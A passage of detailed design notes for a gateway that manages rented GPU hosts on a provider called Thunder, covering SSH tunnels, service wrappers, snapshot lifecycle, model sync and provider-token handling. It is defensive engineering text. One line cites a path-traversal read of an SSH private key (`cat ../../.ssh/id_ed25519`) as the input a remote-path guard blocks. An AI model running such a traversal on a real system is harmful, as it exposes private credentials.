→ "cannot read Thunder's vCPU options for <gpu> ×<n> — set vcpus explicitly or try
again", never a guess) and refuses a typed count the specs know is not offered
("l40 ×1 offers vCPUs 6, 8, 12"); `options_refusal` is the Save's half (unknown specs
cannot judge → None); `effective_vcpus`/`blank_label` feed the card and the form's
placeholder ("included (6 for l40 ×1)"); `create_body` raises on an unresolved blank.
Stored explicit counts stay (no migration). `bootstrap_template` defaults to `AUTO_TEMPLATE = ""` shown as "auto"
(Ruling M5): the controller picks `comfy-ui` when a ComfyUI service is attached at
the first start, else `base` — a fixed `comfy-ui` default gave every vLLM-only host
the template's ComfyUI and its bundled models. The rest is the API model: Thunder has
NO stop — "off" is snapshot → delete, "on" a new instance whose `template` is the
snapshot's name — and IP, ssh port and host key change per instance.
`create_body` int()s the RESOLVED options ("8" would be a 422); `parse_instances`
takes the map OR the list shape, every field optional, counts arriving as STRINGS, and
an unknown status reads as "not finished yet" (the values are undocumented — the
controller bounds the wait). `choose_disk_gb` = models + base install + reserve, never
below the snapshot's `minimumDiskSizeGb` (Thunder refuses the restore), the spec
minimum or 100 GB per GPU, rounded up to 10, `DiskTooSmall` above the spec maximum —
disks only GROW, so this is also what every later snapshot carries. `hourly_cost` = the
GPU config's rate + vCPUs above the spec's SMALLEST option × `additional_vcpus` + disk
BEYOND the included 100 GB per GPU (the plan's full-size billing was a defect), None
without a price — a made-up number is worse than none. Snapshots are named
`aihub-<slug(host name)>-<YYYYmmdd>t<HHMMSS>z` (fully lowercase: `[a-z0-9-]` is the one
rule Thunder could enforce) and `_owned` needs that exact stamp shape, so a hand-made
`aihub-x-final` is never ours; ownership, `newest_ready` and `rotation` run on the
HOST name (R-W4) — `rotation` deletes only OLDER snapshots of this host (by
`createdAt`, not the name) and only once a NEWER READY one exists — the last READY one
never, FAILED ones always; `foreign_snapshots` lists `aihub-` snapshots no host owns
with $/month (display only — a deleted host leaves its snapshots behind, and a
snapshot named after a pre-split BACKEND is foreign too). `test_thunder.py`.

### `hostapi.py`

The HTTP half of a provider and the registry.
`PROVIDERS = {"thunder": (thunder, ThunderApi)}` + `provider(kind)` (→ tuple or None,
a non-string is None) is the ONE place the console (the Provider select, the option
form) and the controller look a provider up — a second list would let the form offer
a provider the controller cannot drive. `ProviderApi` holds every rule a REST client
of a billing API gets wrong silently: `httpx.Timeout(30, connect=10)`; ANY 2xx is
success (Thunder's create answers 201, its snapshot create 202 — `== 200` calls a
paid create a failure); a transport failure is an `Error` NAMED by its type (`str()`
of an httpx error can be empty); every error text passes `_redact` (an API that echoes
the request, Authorization included, must not put the token into the panel or fault
log) and is clipped; `_by_id` tries the UUID first and the index only on a 404
(Ruling 11: the docs contradict each other, and a reused index can name a stranger's
machine — a 400/422 for the wrong form does NOT fall back); `_cached` fetches a price
list once per hour and `cached()` hands a synchronous view the last body. A provider
is its class attributes: `API`, `ITEM_PATH` (`/instances/{id}/{suffix}`; the base has
none and `_by_id` refuses without one) and `Error` (`thunder.ThunderError`).
`test_hostapi.py`.

### `services.py`

The service PROFILES (pure: imports only `sshrun`, returns remote
command strings and stdin bytes, `hostctl` runs them), picked by backend TYPE
(`profile_for`: `comfyui` → `COMFY`, `openai` → `COMMAND`, anything else None = cannot
run on a managed host). ComfyUI: set up by the ComfyUI bootstrap (no per-service
script), run by the `~/start-comfy.sh <port>` loop it writes — the loop takes the
service's REMOTE port (M4 d), so a ComfyUI on another port than 8188 is started,
probed (`/object_info` = 200) and restarted there; default port 8188. Command (vLLM,
llama-swap, any OpenAI-compatible server): the backend's `svc_setup` (optional, run
once per sha256 — `setup_hash`, CRLF→LF first: a browser textarea's `\r` is a
different command), `svc_start` (required) and `svc_health` (default `/v1/models`,
regex `^/[A-Za-z0-9._~/?=&-]*$`; 200, 401 or 403 = up — R-W9: a server with its own
API key answers 401 and IS up); default port 8000. The gateway writes
`~/gw-svc-<slug>.sh` (flock'd `~/gw-svc-<slug>.lock` holding the loop's pid, a
`while :` loop running `bash -c "$GW_START"`, fd 9 closed for every child, log
`~/gw-svc-<slug>.log`, and its OWN `HF_HOME=~/hf-cache-<slug>` — R-W2: `~/hf-cache`
belongs to the model sync, whose unknown/prune lists would otherwise hold LLM weights)
and starts it with `setsid nohup`; the setup runs as `bash -s` tee'd to
`~/gw-svc-<slug>.setup.log` (like the bootstraps: after a timeout the log end is
still readable). **The admin's text is never in a command** (visible to every
process on the VM via `ps`, and logged): the setup script goes on stdin, the start
command as a quoted heredoc INSIDE the wrapper — whose delimiter is derived so no line
of the text equals it — which is itself streamed into `cat >` and renamed into place
(the running loop keeps its inode). Stop is by the LOCK: `setsid` made the loop a
process-group leader, so `kill -- -<pid>` ends the loop and every child (TERM, ≤ 20 s,
KILL), and only a HELD lock is trusted — a pid in a lock nobody holds belongs to a
process long gone, or to a stranger by now; restart = stop + fresh loop, so a
rewritten wrapper (changed `svc_start`) actually runs. `slug(name)` = `[a-z0-9-]`, ≤ 48
chars, unique per host (R-W8). `validate` refuses with FIXED texts only (the admin's
text never echoes into an error). **Exposure check** (Ruling M6): `LISTEN_CMD`
(`ss -ltnH`) + `exposed_listeners(out, port)` (loopback = `127/8`, `::1`, v4-mapped
loopback; `0.0.0.0`/`*`/`::`/any other address is exposed) + `exposure_warning`; the
controller marks a command service due when its status turns `up` (and on resume's
probe) and the next tick's `_check_exposures` sets the service's `warning` — a
`--host 0.0.0.0` vLLM is unauthenticated and reachable from outside the VM, yet looks
exactly like a loopback bind through the tunnel; shown on the card's row, never killed.
`test_services.py` (pure + a real `bash -c` run of the wrapper against a temp HOME).

### `sshrun.py`

System-`ssh` plumbing (no asyncssh/paramiko: no new dependency, and
OpenSSH already gives forwards that die loudly on `ExitOnForwardFailure`, keepalives,
a known_hosts file per instance and ControlMaster multiplexing). Pure argv builders:
`ssh_base` (`-F /dev/null` — no user/system ssh_config can add a LocalForward,
ProxyCommand or identity to the privileged tunnel; `control_argv` passes it too —
BatchMode — a prompt would hang a subprocess nobody answers —
IdentitiesOnly, the caller's known_hosts, keepalives, ConnectTimeout), `tunnel_argv(key,
kh, host, port, forwards, ctl_path)` — ONE ControlMaster per host (`-N -M -S <ctl>
-o ControlPersist=no -o ExitOnForwardFailure=yes`, one `-L 127.0.0.1:<l>:127.0.0.1:<r>`
per service, loopback on BOTH ends; exact duplicates dropped, one local port to two
remote ports refused — it would take every forward down at once; empty = a bare
master) — and `control_argv` (`-S <ctl> -O forward|cancel -L …`; `exit`/`stop` refused,
they would end every service's tunnel), run by async `control()` → `(rc, reason)`. That
is R-W1: a forward added or removed while the host runs never restarts the tunnel under
another service's stream. `check_ctl_path` (absolute, no `%`/`$`/`~` — ssh expands all
three in `-S`, so the path is passed ONLY via `-S`, never as `ControlPath=` — no
control characters, ≤ `CTL_PATH_MAX` = 86 BYTES: sun_path 104/108 minus the 17-byte
temp name the master binds first); `prepare_ctl_path` (called only right before a
master spawns: parent dir 0700, a STALE socket — connect refused — removed, since a
master finding one runs WITHOUT a control socket and every later `-O forward` fails;
a socket something listens on, or any non-socket, is left in place with a
`ValueError`, and an unjudgeable probe is a named `ValueError` too, M3). Every argv
ends `-- <host> [cmd]` (a host starting with `-` is otherwise an OPTION), remote words
are the caller's to `q()` (= `shlex.quote`), and nothing secret is ever in argv
(world-readable in /proc) — the key is a FILE. `safe_rel` is the remote path guard
(absolute, `..`, dot segments such as `hf-cache/.token`, control characters,
backslashes): quoting stops the shell, not `cat ../../.ssh/id_ed25519`. `run` is
one-shot with stdin through a PIPE and answers a timeout with `(124, b"", b"timeout")`
— everything read so far is lost, which is why every script tees its own log on the
box. `pipe` (the LAN stream) copies one process's stdout into another's stdin in 1 MiB
chunks and ends BOTH on an idle timeout, a destination that died, and cancellation —
a source writing into a pipe nobody reads hangs forever. `Supervisor` keeps the tunnel
up with a doubling backoff (reset after a stable minute), logs the stderr tail of
every exit (a changed host key and a refused port look identical otherwise), keeps
`last_spawn_error` (cleared by a good spawn — M3: a tunnel that can never start must
not read like a restart), and on `stop()` ends AND reaps its ssh: an orphan `ssh -N`
keeps the local port bound and the next tunnel exits at once. `running` means "an ssh
is alive right now", never "supervision active" and never "port free". Processes end
by pid (`_signal`), never `proc.kill()`. `test_sshrun.py`.

### `hostctl.py`

One `Controller(host, services, deps)` per MANAGED HOST (formerly
`thunderctl.py`): the lifecycle, the tunnel, the
services, the model sync. Never imports `main` — everything arrives in `Deps` (store
I/O, `set_enabled`, `begin_drain`/`cancel_drain`/`hold_routing`/`inflight`/
`is_draining`, the fault log, the probes
`probe_comfy`/`probe_http`, both bootstrap scripts, ssh `run`/`control`/`pipe`/`spawn`,
the model-sync callables taking a SERVICE bid). The provider module and API class come
from `hostapi.provider(host["provider"])` (unknown → `ValueError`); every provider
call goes through `self._prov`/`self._Error`, so a second provider is data, not a fork.
**Host vs service** (R-K1): the machine's — phase, instance ids, snapshots (by host
name, R-W4), `<kind>.key` + `<kind>-known_hosts/<uuid>`, the control socket, the
bootstrap flags, and the faults of creating/snapshotting/deleting it, booked on the
pseudo backend `{"name": <host>, "type": "managed-host"}` (the fault log groups by
backend+type) — vs one service's: its backend's `enabled`, its drain, its forward, its
status in `State.services` (`{bid: {status starting|up|setup failed|down, error,
setup_hash}}`), and the faults of setting it up, starting it or syncing its models,
booked on its backend (name/type/host/url only — the dict holds admin text).
`set_services(list)` hands over the attached backends (main, per rebuild);
`_problems()` marks those that cannot run — no profile, bad ports, `validate`, a second
ComfyUI, a duplicate local or remote port, a command slug collision — `down` with the
cause: no forward, never enabled (enabling a duplicate-port backend would route to
ANOTHER service), never started, and attached like a new one once fixed.
**Tunnel** (R-W1): the Supervisor's argv carries every current forward; a change while
it runs goes through `reconcile_forwards()` → `deps.control(forward|cancel)` (serialised
by `_fwd_lock`), never a respawn; a master that died is respawned with all of them. A
forward the master refuses (port busy) marks only THAT service `down` with ssh's
reason, is kept OUT of a respawned master's argv (ExitOnForwardFailure would take the
whole tunnel down) and retried with a doubling backoff (5 s → 300 s); success resets it
to `starting` and the tick brings it up (M4 b). The control socket is
`<datadir>/<kind>-ctl/<slug>-<sha8>` (the hash keeps names that slug alike apart — a
shared path would let one controller delete the other's LIVE socket); when that
exceeds 86 bytes, `/tmp/ai-hub-<uid>-ctl/<kind>-<slug>-<sha8>` (Ruling M2; must be a
real dir owned by this uid — the unit's `PrivateTmp` makes /tmp private), else the
card shows `tunnel_error`. The state is persisted on EVERY phase change (store setting
`host_state`, one entry per HOST name): an instance bills whether or not the gateway
remembers it; a failed save is kept in `persist_error` (card + `view()`), and one right
before the create POST ends the start in `off` instead of creating an instance no
restart could find. An unreadable record makes the controller `failed(load)` with
saving SUPPRESSED and start refused (it may name a billing instance); the log ring and
the transfer table are not persisted (a stale "40 %" after a restart would lie). The
rules everything else rests on:
**Identity** (Ruling 10): Thunder REUSES instance indices, so a mutating call only
ever uses an item found BY UUID in a FRESH `/instances/list` of the same operation
(`_find_ours`); a stored index alone counts only when that fresh list confirms the
uuid there or — uuid unknown — that we created it (template + `createdAt` window).
Deleting a stranger's instance is irreversible; an orphan of ours at worst shows as a
warning. The uuid is persisted BEFORE the first wait of a create.
**Never `off` without confirmed gone**: an instance counts as gone only after
`_ABSENT_CONFIRM` (2) consecutive fresh lists without it — `parse_instances` reads
any odd 2xx body as `[]`, and one bad answer must not make the controller forget (and
stop deleting) what bills; one that stays is `failed(deleting)`, and only a
confirmed-gone instance clears the ids and `started_at` (the session cost stops there).
**Start** (`start()`): refused before any call — it raises the FIRST item of
`start_blockers()`, the pure list (memory only, no provider call) the card disables its
Start button from, so the two cannot disagree: the state not loaded, an op in flight,
a phase that is not startable, no service, none that can run (the per-service causes),
a bad commit (only with a ComfyUI service), no token (`no <NAME> API token set — enter
it under Server → API Keys`); the unreconciled uuids are NOT in it (they
are judged by a fresh list inside the op). `checklist()` →
`[{ok, text, required[, key]}]` (the token — `key: "token"`, which the card links to
Server → API Keys —, a runnable attached backend, and — with a ComfyUI service — the
optional LAN source) is NOT part of `view()`: the LAN check reads the store and `view()` runs every
few seconds for the Dashboard; main's `host_view` adds both → enable EVERY runnable service (`_enable`; one failing =
`_PreCreate`, the ones already enabled are disabled again) → newest READY snapshot of
this host, else the template (`bootstrap_template`, "" = auto, M5) → `/v2/specs` and
`resolve_options` (a blank vcpus = included; a failing fresh fetch falls back to the
provider's last CACHED list — its own list, not a guess; no cache, or a count not
offered = `_PreCreate`, `off`, no create; a typed count with no specs at all still fails
the start as before, and the "(an instance may exist anyway …)" note is added only once
the create was POSTed — `_create_posted`; `State.vcpus` records the created count, `vcpus_view()` = it while
the instance runs, else what a start would use — `view()["vcpus"]` and `cost_per_h`
read it, the card says "vCPUs included" when it is None) → `choose_disk_gb`
(from the manifest copy stored for THAT snapshot id) → create → poll (15 min + 8 min
per 100 GB) → the port guard `_ensure_ports_closed` (`httpPorts` non-empty → removed
and re-checked; `bootstrapping`/`starting` are never entered with one open, and an
attach to a running host runs it too: Thunder's forwarding has no auth) → a fresh
known_hosts per uuid → tunnel → the bootstrap split (R-W3): the HOST bootstrap
(`ops/host-bootstrap.sh`, every host, first start or a snapshot taken before it
finished; `~/gw-host-bootstrap.log`, 30 min) and — only with a ComfyUI service — the
ComfyUI bootstrap (`ops/thunder-bootstrap.sh`, `~/gw-bootstrap.log`; the node list
`~/.gw-nodes.txt` is uploaded BEFORE the host bootstrap so its template-pack report
skips our own packs; an empty list uploads `ops/thunder-nodes.default.txt`), both
judged by their `GW:` lines BY TAG (`parse_bootstrap`/`bootstrap_verdict`: any
`GW:NODE_FAIL` fails even after `GW:DONE`, Ruling 9; while either — or a command
service's setup — runs, `_run_script(which=…)` starts a display-only side task that
every `_BOOTSTRAP_POLL_S` (15 s) reads the log's end with the FIXED `bootstrap_poll_cmd`
— a grep count of `node … @` lines, the WHOLE log's last `GW:PHASE` (a verbose phase
scrolls its marker out of the window) and `tail -n 40` of the one constant path, 20 s
timeout, failures ignored; the phase never moves back to unknown, and a poll is applied
only to the run it was started for — into `view()["bootstrap_running"]` (phase, last line, step
of `HOST_BOOTSTRAP_PHASES`/`COMFY_BOOTSTRAP_PHASES` — pinned against the scripts'
`phase` calls —, node i/N, fraction; memory only, a new phase logged once), cancelled
and cleared in a `finally`; the card shows it instead of the red `bootstrap_incomplete`
note, which appears only with nothing running and no start on its way to the
bootstrap (in `bootstrapping` only until the ComfyUI service is `setup failed`) — 2026-10-01, a normal 20-min first bootstrap read as "stuck") → per service: setup if its hash
differs, start, probe (command 20 min, ComfyUI 10 min) → sync → `ready`. The host is
`ready` once the VM runs and the tunnel stands; a service's setup or start failing is
THAT service's `setup failed`/`down` + a fault on its backend, the instance kept and
the other services running (M4 g) — the host fails only on what is the machine's
(provider, ssh, port guard, host bootstrap). Each script keeps its own done-flag that a
snapshot inherits (`host_bootstrapped` / `host_incomplete_snapshots`,
`bootstrap_incomplete` / `incomplete_snapshots` — ComfyUI only — and
`no_comfy_snapshots` for a disk that never had ComfyUI, so attaching one later
bootstraps it without calling the snapshot broken); `_ready()` counts an unfinished
host bootstrap as done (finished by hand) and clears the ComfyUI flag only when ComfyUI
is `up`; the host bootstrap's `GW:UNKNOWN_MODEL` report drops every path a manifest
knows (our synced models are never "unknown"). The command setup hash is tied to the
DISK: recorded per snapshot (`setup_snapshots`), restored from the snapshot at create,
"" on a template — a hash from another disk would skip a setup that disk needs. Before
the create a failure is `off`, after it `failed(<phase>)` with the instance KEPT for
diagnosis. A start is refused while `unreconciled_uuids` (instances seen next to an
unreadable record) are still listed — gone only after `_ABSENT_CONFIRM` lists without
them, checked INSIDE the start op, so a stop during the check aborts it — *Forget
unreconciled* is the operator's reset.
**Attach/detach while running** (`_reconcile_services`, the 5-s tick): `_attached`
(bid → signature: type, remote port, problem, setup hash, wrapper hash; local port and
health path apart — they only re-probe) is diffed against the current list and ONE op
"updating services" runs (abortable by a stop): new → enable, forward, port guard,
setup if needed, start, probe; changed → setup if needed + restart, but only once idle
(`_restart_when_idle`: `deps.hold_routing(bid, True)` — main's `_hold_routing` puts it
in `_draining` WITHOUT the finalize that would disable it — then waits for
`inflight == 0` up to `_RESTART_WAIT_MAX_S` (600 s) as status `restart pending`, and
gives routing back in a `finally`, a stop's abort included; a restart on every config
save killed what the service was answering; the Restart button stays immediate);
local-port/health-path-only → probe; detached → the
profile's `stop_cmd` (+ transfers ended for ComfyUI), forward cancelled, and NEVER
`set_enabled(False)` (R-K2: `enabled` belongs to the host the backend is on NOW — a
backend moved H1 → H2 or to a real URL is not H1's to switch off). A ComfyUI attached
to a running host is bootstrapped inside that op (`_ensure_comfy_bootstrap` refuses
outside an op or during a stop). Buttons: `restart_service(bid)` (ComfyUI →
`restart_comfy`, stop the loop's group + start fresh on its port; command → stop +
start, host phase untouched) and `resetup(bid)` (forced setup — ComfyUI: the bootstrap
— then restart; the host stays `ready`); both op-guarded.
**Stop aborts start** (Ruling 13): `stop()` cancels a start/restart in flight and stops
from the phase it reached — before any bootstrap (`creating|restoring|connecting`) the
instance holds nothing worth a snapshot and is deleted straight away. Otherwise
draining (`begin_drain` for EVERY service, then all `inflight == 0` and none still
draining; one that cannot drain is `failed(draining)`, instance kept; `waiting_jobs`
per bid on the card) → every transfer cancelled AND awaited (`_cancel_sync_tasks`;
else the snapshot freezes growing `.part`s, or an in-flight sync replaces the
manifest) → pruning (a host without ComfyUI: only unfinished downloads — no plan, whose
prune list would be every synced file) → snapshotting (the name is persisted BEFORE the
POST and looked up before creating, so a restart never takes two; a FAILED snapshot of
that name is never adopted — a new one is taken) → deleting → `off`, which disables
the services attached AT THAT MOMENT. A service list handed over during a stop (Ruling
M4 a) is kept in `_pending_services` — the drain's list stands, nothing attaches into a
stopping host — and applied at `off` BEFORE the disable (so a backend moved away
meanwhile is left alone). A list that differs only in `enabled` (`_same_services`: per backend id, in any
order — a `priority` edit only re-sorts — ignoring `enabled` and `_`-keys) is NO change: it is the stop's own drain finalize coming
back through main's rebuild — its fresh dicts are kept, nothing goes pending, nothing is
logged; once the phase is `off` a list applies at once even while the op is still
"stopping"; and `off`'s `_disable()` skips a service whose CURRENT dict says `enabled is False` —
only then: absent, None or any other value is disabled again, since a backend left
enabled after `off` routes to a dead tunnel (the drain did it — thunder-1's first stop disabled it twice and logged "services
changed" four times; an explicit list, a failed start undoing its enable, is always
disabled). A pending list that ends up equal again by `off` logs "services unchanged
after all", closing its "while stopping" line. A backend that list no longer names also LEAVES the drain at
the next poll (`_leave_moved`: `deps.cancel_drain`, no longer waited on) — left in it,
routing skipped it on its new host — and main's `_finalize_drain` disables only a
backend still on the host it named when its drain began (`_drain_host`), so a last H1
request ending after H2 enabled it cannot switch it off (R-K2). `watch_snapshots()` settles the pending snapshot: READY →
`rotation`; FAILED → fault `lifecycle`/`snapshot_failed` and the previous READY one
stays the template. `resume()` after a gateway restart reconciles with the list (an
interrupted stop runs on; a live instance gets its tunnel back with every forward,
each service probed on its OWN forward and only a non-answering one restarted — a
command service whose setup changed meanwhile gets setup + restart; an interrupted
setup is `setup failed` naming its log, never run twice; a vanished instance is `off`
+ `instance_vanished`); foreign instances are shown with $/h and NEVER adopted or
deleted. `refresh_account()` re-reads snapshots and foreign instances every 10 min
(`_ACCOUNT_S`) and the price list hourly, and books `lifecycle`/`instance_vanished`
(phase untouched — that is the stop path's call) when our uuid is missing from two
refreshes in a row; `view()["long_running"]` (> 24 h) drives the card and Dashboard
banner.
**Model sync** (`sync_once`, for the host's ONE ComfyUI service — `_plan_bid`; no
ComfyUI service = no plan, `_compute_plan` refuses): the destination index is rebuilt
by `find` over both roots on EVERY plan (the manifest `~/.gw-modelsync.json` records
where a file CAME from, never that it exists), `modelsync.plan` decides, and
`plan`/`ready_aliases` are REBOUND whole there and nowhere else (routing reads them from
a worker thread via `is_alias_ready(bid, alias)`/`alias_status(bid, alias)`). What only
the controller knows joins an alias's `blocked`: a LAN source that is not usable
(`waiting for LAN source (…)`), a transfer that gave up (fault
`sync`/`transfer`), a disk that cannot grow within the spec maximum (it grows by
`modify` otherwise). Ruling 18: an alias still waiting on a LAN file or a failed
transfer fetches none of its URL files either — nothing that cannot make it ready this
session goes onto the paid disk. URL files: HEAD for the size, ≤ 3 `curl`s ON the
instance (`setsid`, a lockfile holding the pid, `--config -` so the options — the HF
token included, and only for a `huggingface.co`/`hf.co` host, checked before the
command is built — travel on STDIN, never argv; `GW:STARTED` only once the lockfile
names the running curl, else `GW:START-FAIL` = a failed attempt — a stop's kill in
that window missed the curl), and a live lockfile is ADOPTED after a gateway restart,
never answered with a second curl on the same `.part`. A 2xx HEAD naming length 0 is
an unknown size; Sync now re-asks unknown and failed HEADs. A URL download's size or
sha256 MISMATCH is final at once (`_finish`: the same URL serves the same bytes — the
three attempts were three full downloads on a billed instance), and so is a 4xx
(`curl_http_status` reads curl's exit-22 line; `http_status_final`: 408/429 excepted);
5xx, 429 and transport failures keep the three attempts, and a LAN transfer's mismatch
stays non-final (`forget_sha` → re-hash: the share's file may have changed in place).
**URL fallback** (model sources): a URL that ended final — mismatch, 4xx, three
failures — for a file the share ALSO lists (its last good listing, `_share_lists`)
is given up for the share's copy: `_fall_back` FIRST runs `_abandon_cmd` (the curl the
lockfile names gets TERM/KILL — an attempt that gave up on unanswered polls leaves it
running — and the SHARED `.part`, holding URL bytes the LAN stream would resume onto,
is removed; `GW:ABANDONED` or no switch: the file then gives up as before), then
records `_url_fallback[path] = url`, logs once and books fault `sync`/`url_fallback`
with a reason that names a size difference as such ("size differs: the URL's file is
…, the share's copy … — syncing the share's copy", review M-3). `_compute_plan` hands
`plan` the URL sources WITHOUT those (`_without_fallbacks`, explicit and derived
alike) → the plan says `lan`; keyed on the URL — an entry naming another URL, or a
Check & save / remove of the path (`Controller.forget_fallback`, called by main on
EVERY controller, an `off` one included, final review I-1), drops the record and it is
tried by itself; Sync now clears it with `_failed`, EXCEPT for a path whose
transfer still runs (the URL's curl would resume onto the LAN's `.part`, fail the same
way, and the abandon would discard the LAN progress). The record is PERSISTED
(`State.url_fallback`/`url_fallback_why`) for the same reason: a gateway restart during
the fallback's LAN transfer must not plan the URL again — with its CAUSE
(`url_fallback_cause`: `verdict` = mismatch, 4xx, an invalid entry; `transport` = the
three attempts ran out on 5xx/429/dead connections; a record without one is a verdict):
`_created` drops the `transport` records for a NEW instance (they were about the last
session's network — kept, the next session would plan `lan` for good), the verdicts
stay. A gateway restart against the SAME instance (`resume`) keeps them all. A URL-only file
gives up and blocks as before; Ruling 18 holds (a fallen-back file waits for an
unusable LAN source like any LAN file). `view()["url_fallback"]` = `{path: reason}`,
no URL (a catalog URL may carry a query token). Every plan also drops entries of the
host bootstrap's template report (`bootstrap_unknown`, the card's "Models the template
brought along") that the fresh destination index lacks (`_prune_template_report`,
persisted). LAN files:
`LanSource` (ONE per gateway, `main.modelsrc()`: `modelsrc.key`, the host key pinned in
`modelsrc-known_hosts` with `StrictHostKeyChecking=yes` — pinned only by a POST
carrying the fingerprint `scan()` showed; `modelsrc_host` held to `_VOICE_HOST_RE`
before any argv and WITHOUT a default — blank is `hostctl.SRC_UNSET` ("LAN model
source not configured — enter the share host under Server → Models") and never reaches ssh (a
baked-in LAN address sent operators to create a user on a hypervisor; a leftover pin
next to a blank or non-plain host is pinned for NOBODY — `_pinned` needs a plain host —
so the card shows the install text, not "pinned · List now"); a pin for a
PREVIOUS host names itself instead of failing as "unreachable"; listing cached 10 min,
re-read at every start, on Sync now and on the card's *List now* —
`main.modelsrc_list` = `refresh(force=True)`, which needs the share only, no running
instance: without it a fresh pin read "not listed yet" until a RUNNING host's next
sync, i.e. "still broken") streams
exactly ONE file per host through the gateway (`pipe`: the share's `cat <rel>
<offset>` into `flock -n … cat >> <rel>.part` — a second appender exits 75), resumed
from the `.part`'s size, sha256 on both sides; the HF cache's snapshot symlinks are
recreated. The share's sha256 cache is PERSISTENT (model sources I-4/R-2): store
setting `modelsrc_sha` = `{"host": <modelsrc_host>, "files": {path: [size, sha256]}}`,
read and written through `LanSource(load_sha=, save_sha=)` (main's
`_modelsrc_sha_load/_save`; LanSource imports neither main nor store) — read only when
its `host` is the configured one, dropped whole on a host change (with the listing),
written after EVERY hash (every LAN transfer hashes, so each LAN-synced file has its
sha for free), dropped by `forget_sha` in both copies, and pruned of paths a fresh
listing no longer has at that size. Hashes run ONE at a time (`_hash_turn`; a second
request for one file takes the first's answer) by priority — `sha256(…, background=)`
0/False a transfer's, 1/True a Check & save's, 2 a directory check's background
confirmation, 3 the LoRA trigger-word worker (`main.lora_meta_pass`, lowest of all)
(M-5 / review-3 M-3: a LAN transfer holds the one stream slot until its
hash answers, and the next Check & save must not wait behind hours of confirmations;
a hash already running is not interrupted), `hash_queue()` lists the waiting paths in the order they will run (the
running one first), `sha_files()`/`known_sha()` read without hashing,
`sha_generation` changes with the cache; `sha256` raises RuntimeError only (an unset
host included). `_sha` is replaced, never mutated in place — `sha_files()` runs in a
worker thread — and every store write is numbered when its record is built, written
off the loop (`forget_sha`/`_follow_host` via the executor) and never overwrites a
newer one. `modelsrc_sha` is in `store._BULK_SETTINGS`: read through `get_setting`
only, never part of `get_settings()` (the Server tab and startup overlay would parse a
record that grows with the share). `main._share_sha_files()` is the ONE reader the
plan (`_host_deps`' `url_catalog` → `modelsync.url_catalog(…, share_sha)`) and the
overview use. Triggers: the start path, a 5-s alias-signature poll in `run_forever`, a
changed LAN source, a re-plan when a transfer ends and every 60 s while one runs. A
sync re-checks the phase after planning: a plan about an instance on its way out
never grows its disk or replaces the manifest the snapshot records.
**main's half**: `host_controllers` (host name → Controller); `sync_host_controllers()`
runs inside `rebuild_backends` BEFORE host grouping and the route index (it writes the
derived URL onto the dicts the adapters are built from): a controller per
`managed_hosts` entry (an existing one keeps its INSTANCE and gets the new entry and
service list; one whose entry is gone is retired only when `off`, idle and without a
pending snapshot — kept with a warning otherwise; an unknown provider or a
constructor that raises is booked in `_host_errors` — token redacted — and shown
"not driven", never aborting the rebuild; a provider change is never applied).
Attached = STORE backends with `host == name`; a CONFIG backend (`config_backends`)
naming a managed host is NOT attached (R-K3: its store copy would override the config
wholesale) — warned once and listed `not_attachable` on the card. Since config.yaml
backends are imported into the store once, `config_backends` is empty in a real
process except for an entry the import could not take (see store.py), so this is
the fallback path only. `_attach_fields`
sets `remote_port` (profile default when unset), `local_port` and `url =
http://127.0.0.1:<local_port>` on the live dict and the store row (only on change).
`assign_local_port(name, type, prev=None)`: the row's port while valid and not held,
else the lowest free one of 18100–18999; held = every other backend's port plus the
ports other controllers still forward for backends that no longer exist; a port a
controller forwards for THIS backend wins over a row that merely claims it (the
claimant moves), and `prev` (a console rename's old identity) keeps the port across the
rename — a port that moves takes the URL from under running jobs. Lookups all go
backend → `host` → controller → service (R-W7, `_host_ctl`, only if `has_service`):
`modelsync_gate`, `_gated_only_aliases`, `host_view`.
`host_action(name, start|stop|restart_service <bid>|resetup <bid>|forget_unreconciled|
sync|delete_unknown <paths>)` always answers text ("not driven: …" for a host without a
controller). `managed_host_refusal(name, entry, new)`: name `[a-z0-9-]` 1–40, not
starting/ending with `-`; a NEW name collides with nothing (R-W6) — no managed host or
retained controller, no key of the `hosts` map (`store.get_hosts`: rows with a
label/flags, by row name), no backend's `backend_host()` (a URL hostname without a dot
counts: `http://gpu-a:8188` is host `gpu-a`), and no v2 row named or keyed so that the
new host could not cleanly link (one with facets, label/flags or another managed
host, or one NAMED so whose `group_key` differs; an empty, unlinked row keyed by the
name — what deleting a managed host leaves — is linked again) — or two boxes would
share one host policy; the provider known and never changed; `options_of` clean.
`managed_host_refusal` also asks the provider's `options_refusal` against
`provider_specs(kind)` — the first CACHED `/v2/specs` of any controller of that kind
(the specs are the provider's; never a fetch, also bound into admin for the form's
placeholder) — so a vCPU count the configuration does not offer is a 400 at Save when
the specs are known.
`save_managed_host` stores the NORMALIZED options and `{provider, options}` only.
**The API token is the PROVIDER's** (operator test 2026-09-30: a provider shows its
token once, and a per-host field made the operator paste it into every host): one
STRING setting per kind, `provider_token_<kind>`, which `store._is_secret` treats as a
secret (encrypted by `set_settings`, R-W10) and `store.get_settings()` OMITS (the Server
tab and the startup overlay never see it) — read/written only by
`store.get_provider_token`/`set_provider_token` ("" deletes the row) and
`main.provider_token`/`save_provider_token(kind, token)` (unknown provider or a token
with whitespace/control characters refused; CLEARING refused while any controller of
that kind is not idle-off — it reaches every such host at once, and a running one's
stop would 401 into `failed` with the instance billing — rotation stays allowed; then
`apply_managed_hosts()` so running controllers get it at once). `sync_host_controllers` hands each controller
`dict(entry, api_key=<its provider's token>)` — hostctl still reads `host["api_key"]`
— and redacts that token from a constructor's error. `store.set_managed_host` DROPS an
`api_key`; `get_managed_hosts` still decrypts a legacy one for
`main.migrate_provider_tokens()` (lifespan, idempotent): a provider without a token takes
a READABLE per-host token — a host whose `host_state` record names an instance first
(it must stay stoppable), else by host name — never overwriting one, then every entry
loses its copy; a dropped token that DIFFERS from the provider's is a WARNING naming
the host (a second account's host would otherwise first say so as a 401 at its stop);
never the value. `host_view` computes `checklist` only while the host is startable. Views, summaries and `/health`
carry `api_key_set` (the provider's token set?) and `provider_tokens_info()` `{kind:
bool}` only. `suggest_host_name(kind)` → the first `<kind>-<n>` that
`_host_name_refusal` (the name rule + R-W6, shared with `managed_host_refusal`)
accepts — the new-host form's pre-filled name. `host_view` of a driven host carries
`start_blockers` and `checklist`. `delete_managed_host` (and
`managed_host_delete_refusal`, which the card asks) refuses unless the host is `off`,
no op, no pending snapshot, **no backend names it** (it would point at a dead forward
and keep the name taken via R-W6), and — without a controller — the stored record is
readable and says `off` without uuid/index/pending snapshot (an undriven host may still
name a billing instance); deleting also drops its `host_state` record and the
label/flags of the row LINKED to it (found by `managed`, never by name), and unlinks
